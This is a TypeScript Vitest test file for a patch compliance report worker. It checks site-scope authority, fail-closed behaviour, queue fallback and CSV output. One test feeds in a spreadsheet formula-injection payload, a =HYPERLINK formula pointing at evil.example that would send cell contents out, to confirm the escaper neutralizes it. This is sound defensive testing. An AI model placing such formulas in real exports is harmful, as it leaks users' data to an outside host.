import { beforeEach, describe, expect, it, vi } from 'vitest';

const SITE_A = 'aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa';
const SITE_B = 'bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb';
const ORG_ID = '11111111-1111-4111-8111-111111111111';
const USER_ID = '22222222-2222-4222-8222-222222222222';
const REPORT_ID = '33333333-3333-4333-8333-333333333333';

const state = vi.hoisted(() => ({
  report: {} as Record<string, unknown>,
  claimRows: [{ id: '33333333-3333-4333-8333-333333333333' }],
  statusRows: [{ status: 'installed', count: 2 }, { status: 'pending', count: 1 }],
  live: {} as any,
  inArrayCalls: [] as Array<{ left: unknown; right: unknown }>,
  updateSets: [] as Array<Record<string, unknown>>,
  redisAvailable: false,
  queueAdds: [] as Array<{ name: string; data: unknown }>,
  queueAddError: null as Error | null,
  updateScopes: [] as Array<string | undefined>,
}));

/**
 * Faithful stand-in for the real DB-context helpers (#5566): the system helper
 * EARLY-RETURNS into whatever context is already open instead of opening a
 * fresh one, and `setImmediate` propagates the AsyncLocalStorage store out of
 * the request handler. Modelling both with a real AsyncLocalStorage is what
 * makes the difference between "joined the request transaction" and "opened a
 * genuine system context" observable in a unit test.
 */
const dbCtx = await vi.hoisted(async () => {
  const { AsyncLocalStorage } = await import('node:async_hooks');
  return {
    storage: new AsyncLocalStorage<string>(),
    calls: [] as string[],
  };
});

vi.mock('node:fs/promises', () => ({
  mkdir: vi.fn(),
  writeFile: vi.fn(),
  unlink: vi.fn(),
}));

vi.mock('bullmq', () => ({
  Job: class {},
  Queue: class {
    async add(name: string, data: unknown) {
      if (state.queueAddError) throw state.queueAddError;
      state.queueAdds.push({ name, data });
      return { id: 'synthetic-job-id' };
    }
  },
  Worker: class {},
}));

vi.mock('drizzle-orm', () => ({
  and: (...conditions: unknown[]) => ({ op: 'and', conditions }),
  or: (...conditions: unknown[]) => ({ op: 'or', conditions }),
  eq: (left: unknown, right: unknown) => ({ op: 'eq', left, right }),
  lt: (left: unknown, right: unknown) => ({ op: 'lt', left, right }),
  isNull: (value: unknown) => ({ op: 'isNull', value }),
  inArray: (left: unknown, right: unknown) => {
    state.inArrayCalls.push({ left, right });
    return { op: 'inArray', left, right };
  },
  sql: () => ({ op: 'sql' }),
}));

vi.mock('../db/schema', () => ({
  patchSourceEnum: { enumValues: ['apple', 'microsoft', 'third_party'] },
  patchSeverityEnum: { enumValues: ['critical', 'important', 'moderate', 'low'] },
  patchComplianceReports: {
    id: 'reports.id', orgId: 'reports.orgId', format: 'reports.format',
    source: 'reports.source', severity: 'reports.severity', status: 'reports.status',
    requestedBy: 'reports.requestedBy', executionScopeVersion: 'reports.scopeVersion',
    executionScopeKind: 'reports.scopeKind', executionScopeSiteIds: 'reports.siteIds',
    executionScopeUserId: 'reports.scopeUserId', executionScopeFingerprint: 'reports.fingerprint',
    executionScopeCapturedAt: 'reports.capturedAt', executionScopePrincipalKind: 'reports.principalKind',
  },
  devicePatches: {
    orgId: 'devicePatches.orgId', deviceId: 'devicePatches.deviceId',
    patchId: 'devicePatches.patchId', status: 'devicePatches.status',
  },
  devices: {
    id: 'devices.id', orgId: 'devices.orgId', siteId: 'devices.siteId',
    isEphemeral: 'devices.isEphemeral',
  },
  organizations: { id: 'organizations.id', name: 'organizations.name' },
  patches: { id: 'patches.id', source: 'patches.source', severity: 'patches.severity' },
}));

vi.mock('../db', () => ({
  withSystemDbAccessContext: vi.fn(async (fn: () => Promise<unknown>) => {
    dbCtx.calls.push('withSystemDbAccessContext');
    return dbCtx.storage.getStore() ? fn() : dbCtx.storage.run('system', fn);
  }),
  runOutsideDbContext: vi.fn(<T>(fn: () => T): T => {
    dbCtx.calls.push('runOutsideDbContext');
    return dbCtx.storage.exit(fn);
  }),
  db: {
    select: vi.fn(() => ({
      from: vi.fn((table: unknown) => table === 'reports.id' ? undefined : undefined),
    })),
    update: vi.fn(() => ({
      set: vi.fn((values: Record<string, unknown>) => {
        state.updateSets.push(values);
        return {
          where: vi.fn(() => ({
            returning: vi.fn(async () => state.claimRows),
          })),
        };
      }),
    })),
  },
}));

vi.mock('../services/redis', () => ({
  getBullMQConnection: vi.fn(),
  isRedisAvailable: vi.fn(() => state.redisAvailable),
}));

vi.mock('../services/siteScope', () => ({
  decodeSiteScope: vi.fn((row: any, orgId: string) => {
    if (row.executionScopeFingerprint === 'malformed') throw new Error('malformed');
    if (row.executionScopeKind === 'legacy_unscoped') {
      return { version: 1, kind: 'legacy_unscoped', orgId };
    }
    return row.executionScopeKind === 'restricted'
      ? { version: 1, kind: 'restricted', orgId, siteIds: row.executionScopeSiteIds }
      : { version: 1, kind: 'unrestricted', orgId };
  }),
  resolveLiveReportAuthority: vi.fn(async () => state.live),
  intersectSiteScopes: vi.fn((stored: any, live: any) => {
    if (stored.orgId !== live.orgId || stored.kind === 'legacy_unscoped') return null;
    if (stored.kind === 'unrestricted') return live;
    if (live.kind === 'unrestricted') return stored;
    const siteIds = stored.siteIds.filter((id: string) => live.siteIds.includes(id));
    return siteIds.length ? { ...stored, siteIds } : null;
  }),
}));

vi.mock('./workerObservability', () => ({ attachWorkerObservability: vi.fn() }));

// W06 image term — the real SQL is covered by
// services/workloads/imageCompliance.integration.test.ts. Default: no
// workload rows, so the report must be exactly what it was before.
const imageTermsMock = vi.hoisted(() => vi.fn(async () => new Map()));
const scanCountsMock = vi.hoisted(() => vi.fn(async () => ({ scanned: 4, notScanned: 0 })));
vi.mock('../services/patchScanEvidence', () => ({ countPatchScannedDevices: scanCountsMock }));
vi.mock('../services/workloads/imageCompliance', async (importOriginal) => ({
  ...(await importOriginal<typeof import('../services/workloads/imageCompliance')>()),
  containerImageComplianceTerms: imageTermsMock,
}));

import { db, withSystemDbAccessContext } from '../db';
import { unlink, writeFile } from 'node:fs/promises';
import {
  enqueuePatchComplianceReport,
  formatComplianceCsv,
  processPatchComplianceReportJob,
} from './patchComplianceReportWorker';

function report(overrides: Record<string, unknown> = {}) {
  return {
    id: REPORT_ID,
    orgId: ORG_ID,
    format: 'csv',
    source: null,
    severity: null,
    status: 'pending',
    requestedBy: USER_ID,
    executionScopeVersion: 1,
    executionScopeKind: 'restricted',
    executionScopeSiteIds: [SITE_A],
    executionScopeUserId: USER_ID,
    executionScopeFingerprint: 'a'.repeat(64),
    executionScopeCapturedAt: new Date('2026-09-06T12:00:00Z'),
    executionScopePrincipalKind: 'user',
    ...overrides,
  };
}

function installSelects() {
  vi.mocked(db.select)
    .mockReturnValueOnce({
      from: vi.fn().mockReturnValue({
        where: vi.fn().mockReturnValue({
          limit: vi.fn().mockResolvedValue([state.report]),
        }),
      }),
    } as never)
    .mockReturnValueOnce({
      from: vi.fn().mockReturnValue({
        innerJoin: vi.fn().mockReturnValue({
          innerJoin: vi.fn().mockReturnValue({
            where: vi.fn().mockReturnValue({
              groupBy: vi.fn().mockResolvedValue(state.statusRows),
            }),
          }),
        }),
      }),
    } as never)
    .mockReturnValueOnce({
      from: vi.fn().mockReturnValue({
        where: vi.fn().mockReturnValue({
          limit: vi.fn().mockResolvedValue([{ name: 'Acme Corp' }]),
        }),
      }),
    } as never);
}

/** Drain microtask/immediate turns until the deferred inline work has settled. */
async function flushUntil(done: () => boolean, ticks = 50): Promise<void> {
  for (let i = 0; i < ticks && !done(); i += 1) {
    await new Promise((resolve) => setImmediate(resolve));
  }
}

describe('patch compliance report worker authority', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    vi.mocked(db.select).mockReset();
    vi.mocked(db.update).mockReset();
    state.report = report();
    state.claimRows = [{ id: REPORT_ID }];
    state.statusRows = [{ status: 'installed', count: 2 }, { status: 'pending', count: 1 }];
    state.live = {
      ok: true,
      authority: {
        scope: { version: 1, kind: 'restricted', orgId: ORG_ID, siteIds: [SITE_A, SITE_B] },
      },
    };
    state.inArrayCalls = [];
    state.updateSets = [];
    state.redisAvailable = false;
    state.queueAdds = [];
    state.queueAddError = null;
    state.updateScopes = [];
    dbCtx.calls.length = 0;
    vi.mocked(db.update).mockImplementation(() => ({
      set: vi.fn((values: Record<string, unknown>) => {
        state.updateSets.push(values);
        state.updateScopes.push(dbCtx.storage.getStore());
        return {
          where: vi.fn(() => ({
            returning: vi.fn(async () => state.claimRows),
          })),
        };
      }),
    }) as never);
  });

  it('intersects stored and live site scope before the single set-based aggregate', async () => {
    installSelects();

    const result = await processPatchComplianceReportJob({
      type: 'generate-compliance-report',
      reportId: REPORT_ID,
    });

    expect(result?.rowCount).toBe(3);
    expect(state.inArrayCalls).toContainEqual({ left: 'devices.siteId', right: [SITE_A] });
    expect(writeFile).toHaveBeenCalledOnce();
    expect(state.updateSets.at(-1)).toEqual(expect.objectContaining({
      status: 'completed',
      rowCount: 3,
    }));
  });

  it('preserves unrestricted authority without adding a site predicate', async () => {
    state.report = report({
      executionScopeKind: 'unrestricted',
      executionScopeSiteIds: null,
    });
    state.live.authority.scope = {
      version: 1,
      kind: 'unrestricted',
      orgId: ORG_ID,
    };
    installSelects();

    await expect(processPatchComplianceReportJob({
      type: 'generate-compliance-report',
      reportId: REPORT_ID,
    })).resolves.toEqual(expect.objectContaining({ rowCount: 3 }));

    expect(state.inArrayCalls).not.toEqual(expect.arrayContaining([
      expect.objectContaining({ left: 'devices.siteId' }),
    ]));
  });

  it('fails closed without an aggregate or output for disjoint current scope', async () => {
    state.live.authority.scope.siteIds = [SITE_B];
    installSelects();

    await expect(processPatchComplianceReportJob({
      type: 'generate-compliance-report',
      reportId: REPORT_ID,
    })).rejects.toThrow('no current site scope');

    expect(db.select).toHaveBeenCalledTimes(1);
    expect(writeFile).not.toHaveBeenCalled();
    expect(state.updateSets.at(-1)).toEqual(expect.objectContaining({ status: 'failed' }));
    expect(withSystemDbAccessContext).toHaveBeenCalledTimes(1);
  });

  it.each([
    ['legacy authority', { executionScopeKind: 'legacy_unscoped' }],
    ['malformed authority', { executionScopeFingerprint: 'malformed' }],
    ['principal mismatch', { executionScopeUserId: SITE_A }],
  ])('fails closed for %s before reading patch rows', async (_label, override) => {
    state.report = report(override);
    installSelects();

    await expect(processPatchComplianceReportJob({
      type: 'generate-compliance-report',
      reportId: REPORT_ID,
    })).rejects.toThrow('invalid or legacy');

    expect(db.select).toHaveBeenCalledTimes(1);
    expect(writeFile).not.toHaveBeenCalled();
  });

  it('does not duplicate output when another worker already claimed the report', async () => {
    state.claimRows = [];
    installSelects();

    await expect(processPatchComplianceReportJob({
      type: 'generate-compliance-report',
      reportId: REPORT_ID,
    })).resolves.toBeNull();

    expect(db.select).toHaveBeenCalledTimes(1);
    expect(writeFile).not.toHaveBeenCalled();
  });

  it('removes the file it just wrote when the report row was deleted during generation', async () => {
    installSelects();
    let updateCall = 0;
    vi.mocked(db.update).mockImplementation(() => ({
      set: vi.fn((values: Record<string, unknown>) => {
        state.updateSets.push(values);
        const call = updateCall++;
        return {
          where: vi.fn(() => ({
            // First update is the claim; the second is the completion write,
            // which finds no row because the org was erased meanwhile.
            returning: vi.fn(async () => (call === 0 ? [{ id: REPORT_ID }] : [])),
          })),
        };
      }),
    }) as never);

    await expect(processPatchComplianceReportJob({
      type: 'generate-compliance-report',
      reportId: REPORT_ID,
    })).resolves.toBeNull();

    expect(writeFile).toHaveBeenCalledOnce();
    const written = vi.mocked(writeFile).mock.calls[0]![0];
    expect(String(written)).toMatch(new RegExp(`${REPORT_ID}\\.csv$`));
    expect(unlink).toHaveBeenCalledWith(written);
  });

  it('keeps the file when the completion write finds the row', async () => {
    installSelects();

    await processPatchComplianceReportJob({
      type: 'generate-compliance-report',
      reportId: REPORT_ID,
    });

    expect(writeFile).toHaveBeenCalledOnce();
    expect(unlink).not.toHaveBeenCalled();
  });

  it('runs the Redis-down inline fallback in a fresh system context, not the request transaction', async () => {
    state.redisAvailable = false;
    installSelects();

    await expect(
      dbCtx.storage.run('request-org-scoped', () => enqueuePatchComplianceReport(REPORT_ID)),
    ).resolves.toEqual({ enqueued: false });

    await flushUntil(() => state.updateSets.some((v) => v.status === 'completed'));

    expect(dbCtx.calls).toEqual(['runOutsideDbContext', 'withSystemDbAccessContext']);
    expect(state.updateScopes.length).toBeGreaterThan(0);
    expect(state.updateScopes).not.toContain('request-org-scoped');
    expect([...new Set(state.updateScopes)]).toEqual(['system']);
  });

  it('surfaces an inline fallback failure to the caller log instead of swallowing it', async () => {
    state.redisAvailable = false;
    state.report = report({ executionScopeFingerprint: 'malformed' });
    installSelects();
    const consoleError = vi.spyOn(console, 'error').mockImplementation(() => {});

    try {
      await expect(enqueuePatchComplianceReport(REPORT_ID)).resolves.toEqual({ enqueued: false });
      await flushUntil(() => consoleError.mock.calls.length > 0);

      expect(consoleError).toHaveBeenCalledWith(
        expect.stringContaining(`Inline report processing failed for ${REPORT_ID}`),
        expect.any(Error),
      );
      expect(state.updateSets.at(-1)).toEqual(expect.objectContaining({ status: 'failed' }));
    } finally {
      consoleError.mockRestore();
    }
  });

  it('falls back inline in a fresh system context when the enqueue itself throws', async () => {
    state.redisAvailable = true;
    state.queueAddError = new Error('queue.add exploded');
    installSelects();
    const consoleError = vi.spyOn(console, 'error').mockImplementation(() => {});

    try {
      await expect(
        dbCtx.storage.run('request-org-scoped', () => enqueuePatchComplianceReport(REPORT_ID)),
      ).resolves.toEqual({ enqueued: false });

      await flushUntil(() => state.updateSets.some((v) => v.status === 'completed'));

      expect(state.queueAdds).toEqual([]);
      expect(dbCtx.calls).toEqual(['runOutsideDbContext', 'withSystemDbAccessContext']);
      expect(state.updateScopes.length).toBeGreaterThan(0);
      expect([...new Set(state.updateScopes)]).toEqual(['system']);
    } finally {
      consoleError.mockRestore();
    }
  });

  it('places only the report locator on Redis rather than serialized authority', async () => {
    state.redisAvailable = true;

    await expect(enqueuePatchComplianceReport(REPORT_ID)).resolves.toEqual({
      enqueued: true,
      jobId: 'synthetic-job-id',
    });

    expect(state.queueAdds).toEqual([{
      name: 'generate-compliance-report',
      data: { type: 'generate-compliance-report', reportId: REPORT_ID },
    }]);
  });
});

describe('patch compliance report container image term (W06)', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    vi.mocked(db.select).mockReset();
    vi.mocked(db.update).mockReset();
    imageTermsMock.mockResolvedValue(new Map());
    state.report = report();
    state.claimRows = [{ id: REPORT_ID }];
    state.statusRows = [{ status: 'installed', count: 2 }, { status: 'pending', count: 1 }, { status: 'failed', count: 1 }];
    state.live = { ok: true, authority: { scope: { version: 1, kind: 'restricted', orgId: ORG_ID, siteIds: [SITE_A, SITE_B] } } };
    state.inArrayCalls = [];
    state.updateSets = [];
    state.redisAvailable = false;
    state.queueAdds = [];
    state.queueAddError = null;
    state.updateScopes = [];
    vi.mocked(db.update).mockImplementation(() => ({
      set: vi.fn((values: Record<string, unknown>) => {
        state.updateSets.push(values);
        return { where: vi.fn(() => ({ returning: vi.fn(async () => state.claimRows) })) };
      }),
    }) as never);
  });

  const run = async () => {
    installSelects();
    await processPatchComplianceReportJob({ type: 'generate-compliance-report', reportId: REPORT_ID });
    return String(vi.mocked(writeFile).mock.calls[0]![1]).split('\n');
  };

  it('has no image rows when the org has no workload rows', async () => {
    const lines = await run();
    expect(imageTermsMock).toHaveBeenCalledWith({ orgIds: [ORG_ID], siteIds: [SITE_A] });
    // installed / total, total including the failed row
    expect(lines).toContain('"Compliance (%)","50"');
    expect(lines.at(-1)).toBe('"Compliance (%)","50"');
    expect(lines.join('\n')).not.toContain('images');
  });

  it('names the organization, not its id', async () => {
    const lines = await run();
    expect(lines).toContain('"Organization","Acme Corp"');
    expect(lines.join('\n')).not.toContain(ORG_ID);
  });

  it('folds stale and current images in and appends the image rows', async () => {
    imageTermsMock.mockResolvedValue(new Map([
      ['d1', { stale: 1, current: 1, unknown: 3 }],
      ['d2', { stale: 1, current: 0, unknown: 0 }],
    ]));
    const lines = await run();
    // (2 installed + 1 current) / (4 total + 2 stale + 1 current)
    expect(lines).toContain('"Compliance (%)","43"');
    expect(lines.slice(-3)).toEqual(['"Container images out of date","2"', '"Container images up to date","1"', '"Container images not checked","3"']);
    expect(lines).toContain('"Patches, total","4"');
    expect(state.updateSets.at(-1)).toEqual(expect.objectContaining({ rowCount: 4 }));
  });

  it('names the devices without a scan, and has no percentage when none was scanned', async () => {
    scanCountsMock.mockResolvedValueOnce({ scanned: 4, notScanned: 2 });
    const lines = await run();
    expect(lines).toEqual(expect.arrayContaining(['"Devices scanned","4"', '"Devices not scanned","2"', '"Compliance (%)","50"']));

    vi.mocked(writeFile).mockClear();
    state.report = report();
    state.statusRows = [];
    scanCountsMock.mockResolvedValueOnce({ scanned: 0, notScanned: 9 });
    expect(await run()).toEqual(expect.arrayContaining(['"Devices not scanned","9"', '"Compliance (%)",""']));
  });

  it('a severity-filtered report excludes the term', async () => {
    state.report = report({ severity: 'critical' });
    imageTermsMock.mockResolvedValue(new Map([['d1', { stale: 9, current: 0, unknown: 0 }]]));
    const lines = await run();
    expect(imageTermsMock).not.toHaveBeenCalled();
    expect(lines).toContain('"Compliance (%)","50"');
    expect(lines.join('\n')).not.toContain('images');
  });
});

describe('formatComplianceCsv', () => {
  const summary = {
    total: 3,
    installed: 2,
    pending: 1,
    failed: 0,
    missing: 0,
    skipped: 0,
    compliancePercent: 66.7,
    scannedDevices: 2,
    notScannedDevices: 1,
  };

  // The compliance CSV used to hand-roll `${metric},${JSON.stringify(...)}`,
  // bypassing the shared escaper, so a value with a leading formula trigger was
  // emitted verbatim.
  it('neutralizes a =HYPERLINK payload in a metric value', () => {
    const csv = formatComplianceCsv(
      '=HYPERLINK("https://evil.example/?c="&A1,"x")',
      'Acme Corp',
      null,
      null,
      summary,
    );

    const reportIdLine = csv.split('\n').find((line) => line.startsWith('"Report ID"'))!;
    expect(reportIdLine).toBe(
      `"Report ID","'=HYPERLINK(""https://evil.example/?c=""&A1,""x"")"`,
    );
    expect(csv).not.toContain(',"=HYPERLINK');
  });

  it('escapes the header row and every metric name', () => {
    const csv = formatComplianceCsv(REPORT_ID, 'Acme Corp', null, null, summary);
    const lines = csv.split('\n');
    expect(lines[0]).toBe('"Metric","Value"');
    expect(lines).toContain('"Organization","Acme Corp"');
    expect(lines).toContain('"Compliance (%)","66.7"');
    expect(lines).toContain('"Patch source","All"');
  });

  it('names every line in words, without a code', () => {
    const csv = formatComplianceCsv(REPORT_ID, 'Acme Corp', 'third_party', 'critical', {
      ...summary, containerImages: { stale: 1, current: 2, unknown: 3 },
    });
    const lines = csv.split('\n');
    expect(lines).toHaveLength(18);
    expect(csv).not.toMatch(/_/);
    expect(lines).toContain('"Patch source","Third party"');
    expect(lines).toContain('"Severity","Critical"');
    expect(lines).toContain('"Devices not scanned","1"');
  });
});
